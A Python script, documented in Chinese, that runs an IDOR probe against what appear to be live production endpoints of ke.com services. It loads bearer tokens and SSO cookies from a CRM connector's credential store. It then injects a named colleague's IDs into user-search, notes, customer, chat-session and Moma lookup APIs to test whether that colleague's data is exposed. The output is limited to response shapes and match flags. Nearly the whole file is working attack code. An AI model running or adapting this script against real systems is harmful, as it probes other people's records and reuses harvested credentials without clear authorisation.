"""登录态下同事 ID 越权测试（服务器端，只读，脱敏输出）。

令牌=自己（UCID 1000000031696069），注入同事系统号 30334960 / UCID 1000000030334960。
只输出：HTTP 码、业务码、总数、字段名、是否命中共事标识（布尔），不输出任何人员原值。
"""
import base64
import json
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import Cookie, CookieJar

STORE = "/var/lib/crm-connector/credential_store.bin"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36")
SELF = "1000000031696069"
PEER = "1000000030334960"
PEER_CODE = "30334960"
W = "https://wandou.ke.com"
BACKEND = "https://prd-assistant-backend.ke.com"


def call(url, headers=None, data=None, jar=None):
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar or CookieJar()))
    req = urllib.request.Request(url, data=data, headers=headers or {"User-Agent": UA})
    try:
        with opener.open(req, timeout=15) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def j(b):
    try:
        return json.loads(b.decode("utf-8"))
    except Exception:
        return {"_non_json_len": len(b)}


def shape(obj, depth=0):
    """只保留结构：键名、类型、长度，剔除一切标量原值。"""
    if isinstance(obj, dict):
        return {k: shape(v, depth + 1) for k, v in obj.items()}
    if isinstance(obj, list):
        return {"list_len": len(obj),
                "item_shape": shape(obj[0], depth + 1) if obj else None}
    return type(obj).__name__


def has_peer_id(obj):
    blob = json.dumps(obj, ensure_ascii=False)
    return PEER in blob or PEER_CODE in blob


d = json.load(open(STORE))
material = json.loads(base64.b64decode(d["credential_material_b64"]))
refresh = json.loads(base64.b64decode(d["refresh_material_b64"]))
puzu = material["puzu_lease_token"]
wh = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
      "X-Wandou-Client-Id": "wandou-pc", "Origin": W, "Referer": W + "/chat",
      "Authorization": "Bearer " + puzu}
post_h = {**wh, "Content-Type": "application/json"}
out = {"mode": "idor_with_own_token_peer_id", "peer_code": PEER_CODE}


def wandou_get(path, tag):
    s, b = call(W + path, headers=wh)
    jj = j(b)
    out[tag] = {"http": s,
                "code": jj.get("code") if isinstance(jj, dict) else None,
                "success": jj.get("success") if isinstance(jj, dict) else None,
                "shape": shape(jj.get("data")) if isinstance(jj, dict) else shape(jj),
                "contains_peer_id": has_peer_id(jj)}


def wandou_post(path, payload, tag):
    s, b = call(W + path, headers=post_h,
                data=json.dumps(payload).encode())
    jj = j(b)
    data = jj.get("data") if isinstance(jj, dict) else None
    total = None
    if isinstance(data, dict):
        total = data.get("totalCount") or data.get("total")
    out[tag] = {"http": s,
                "code": jj.get("code") if isinstance(jj, dict) else None,
                "total": total,
                "shape": shape(data),
                "contains_peer_id": has_peer_id(jj)}


# ---------- A. UC 通讯录：用同事系统号检索 ----------
wandou_get(f"/api/v1/uc/users/search?query={PEER_CODE}&pageNo=1&pageSize=10",
           "A1_uc_search_peer_code")
wandou_get(f"/api/v1/uc/users/search?query={SELF[-8:]}&pageNo=1&pageSize=10",
           "A2_uc_search_self_control")
wandou_get(f"/api/v1/uc/users/batch?ucids={PEER}", "A3_uc_batch_peer_ucid")
wandou_get(f"/api/v1/uc/users/batch?userCodes={PEER_CODE}", "A4_uc_batch_peer_code")
wandou_get("/api/v1/uc/users/page-search?pageNo=1&pageSize=10&query=" + PEER_CODE,
           "A5_uc_page_search_peer")
wandou_get("/api/v1/uc/org/all-names?orgCode=", "A6_uc_org_allnames_probe")

# ---------- B. 笔记/客源列表：注入同事身份参数 ----------
wandou_post("/api/v3/notes/list", {"pageNo": 1, "pageSize": 10}, "B1_notes_baseline")
for i, extra in enumerate((
        {"managerUcId": PEER}, {"ucid": PEER}, {"ownerUcId": PEER},
        {"agentUcId": PEER}, {"userCode": PEER_CODE}), start=2):
    wandou_post("/api/v3/notes/list",
                {"pageNo": 1, "pageSize": 10, **extra}, f"B{i}_notes_inject_{list(extra)[0]}")

wandou_post("/api/v2/notes/customers/search",
            {"pageNo": 1, "pageSize": 10}, "B7_customers_baseline")
wandou_post("/api/v2/notes/customers/search",
            {"pageNo": 1, "pageSize": 10, "managerUcId": PEER, "ucid": PEER},
            "B8_customers_inject_peer")
wandou_get("/api/v2/notes/statistics", "B9_notes_statistics")

# ---------- C. 聊天会话列表作用域 ----------
wandou_get("/api/v3/aschat/sessions?pageNo=1&pageSize=10", "C1_sessions_baseline")
wandou_get(f"/api/v3/aschat/sessions?pageNo=1&pageSize=10&managerUcId={PEER}",
           "C2_sessions_inject_peer")

# ---------- D. negotiation/page 再探（自/他对照，确认 502 普适） ----------
wandou_get(f"/api/v2/house/resource/negotiation/page?managerUcId={PEER}",
           "D1_negotiation_peer")
wandou_get(f"/api/v2/house/resource/negotiation/page?managerUcId={SELF}",
           "D2_negotiation_self")

# ---------- E. Moma 通讯录（自己的 Moma 会话查同事） ----------
jar = CookieJar()
for n in ("TGC", "TGC_Secure", "security_ticket", "login_ucid",
          "lianjia_ssid", "lianjia_uuid"):
    if refresh.get(n):
        jar.set_cookie(Cookie(0, n, refresh[n], None, False, ".ke.com", True,
                              True, "/", True, True, None, False, None, None, {}, False))


class _NR(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


op0 = urllib.request.build_opener(_NR(), urllib.request.HTTPCookieProcessor(jar))
try:
    op0.open(urllib.request.Request(
        "https://login.ke.com/login?service=" +
        urllib.parse.quote("https://prd-assistant-backend.ke.com/login", safe=""),
        headers={"User-Agent": UA}), timeout=15)
except urllib.error.HTTPError as e:
    loc = e.headers["Location"]
urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(jar)).open(
    urllib.request.Request(loc, headers={"User-Agent": UA}), timeout=15).read()

moma_h = {"User-Agent": UA, "Accept": "application/json"}
for path, tag in (
    (f"/api/ai-analysis/users/search?query={PEER_CODE}&page=1&page_size=10",
     "E1_moma_ai_users_search_peer"),
    (f"/api/aroute/users/page?page=1&page_size=10&query={PEER_CODE}",
     "E2_moma_aroute_users_peer"),
    (f"/api/tab-display/user-preview?ucid={PEER}",
     "E3_moma_user_preview_peer"),
    (f"/api/ai-analysis/users/search?query={SELF[-8:]}&page=1&page_size=10",
     "E4_moma_ai_users_self_control")):
    s, b = call(BACKEND + path, headers=moma_h, jar=jar)
    jj = j(b)
    out[tag] = {"http": s,
                "errno": jj.get("errno") if isinstance(jj, dict) else None,
                "shape": shape(jj.get("data")) if isinstance(jj, dict) else shape(jj),
                "contains_peer_id": has_peer_id(jj)}

print(json.dumps(out, ensure_ascii=False, indent=2))
